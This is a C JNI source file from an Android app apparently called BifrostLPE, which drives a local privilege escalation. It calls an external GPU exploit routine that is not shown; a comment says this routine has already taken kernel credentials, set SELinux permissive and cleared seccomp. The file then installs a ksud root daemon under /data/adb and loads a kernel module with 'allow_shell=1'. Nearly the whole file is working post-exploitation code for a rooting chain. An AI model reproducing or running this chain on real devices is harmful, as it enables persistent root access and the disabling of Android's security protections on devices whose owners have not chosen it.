#include <jni.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <android/log.h>

#define TAG "BifrostLPE"
extern int gpu_poc_exploit(void);

static int copy_file(const char *src, const char *dst, mode_t mode)
{
    int in = open(src, O_RDONLY);
    if (in < 0) return -1;
    unlink(dst);
    int out = open(dst, O_WRONLY | O_CREAT | O_TRUNC, mode);
    if (out < 0) { close(in); return -1; }
    char buf[65536];
    ssize_t n;
    while ((n = read(in, buf, sizeof(buf))) > 0) {
        ssize_t off = 0;
        while (off < n) {
            ssize_t w = write(out, buf + off, (size_t)(n - off));
            if (w <= 0) { close(in); close(out); return -1; }
            off += w;
        }
    }
    close(in);
    close(out);
    chmod(dst, mode);
    return 0;
}

/* Called from Java after the asset files have been extracted to filesDir. */
JNIEXPORT jint JNICALL
Java_com_pavit_bifrostlpe_NativeLoader_runGpuPoc(JNIEnv *env, jclass cls,
                                                          jstring ksudPath, jstring koPath)
{
    const char *ksud = (*env)->GetStringUTFChars(env, ksudPath, NULL);
    const char *ko = (*env)->GetStringUTFChars(env, koPath, NULL);
    __android_log_print(ANDROID_LOG_INFO, TAG, "starting GPU exploit");

    int rc = gpu_poc_exploit();
    if (rc != 0) {
        __android_log_print(ANDROID_LOG_ERROR, TAG, "exploit failed (%d)", rc);
        goto out;
    }

    /* The exploit shellcode already ran commit_creds(init_cred), set SELinux
     * permissive and cleared this thread's seccomp filter. */
    mkdir("/data/adb", 0700);
    mkdir("/data/adb/ksu", 0700);
    mkdir("/data/adb/ksu/bin", 0700);
    int krc = copy_file(ksud, "/data/adb/ksud", 0755);
    __android_log_print(ANDROID_LOG_INFO, TAG, "install /data/adb/ksud: %d", krc);

    int fd = open(ko, O_RDONLY);
    if (fd < 0) {
        __android_log_print(ANDROID_LOG_ERROR, TAG, "open %s failed: %d", ko, errno);
        rc = -2;
        goto out;
    }
    errno = 0;
    long mr = syscall(__NR_finit_module, fd, "allow_shell=1", 0);
    int err = errno;
    close(fd);
    __android_log_print(ANDROID_LOG_INFO, TAG, "finit_module ret=%ld errno=%d", mr, err);
    rc = (mr == 0 || err == EEXIST) ? 0 : -3;

out:
    (*env)->ReleaseStringUTFChars(env, ksudPath, ksud);
    (*env)->ReleaseStringUTFChars(env, koPath, ko);
    return rc;
}
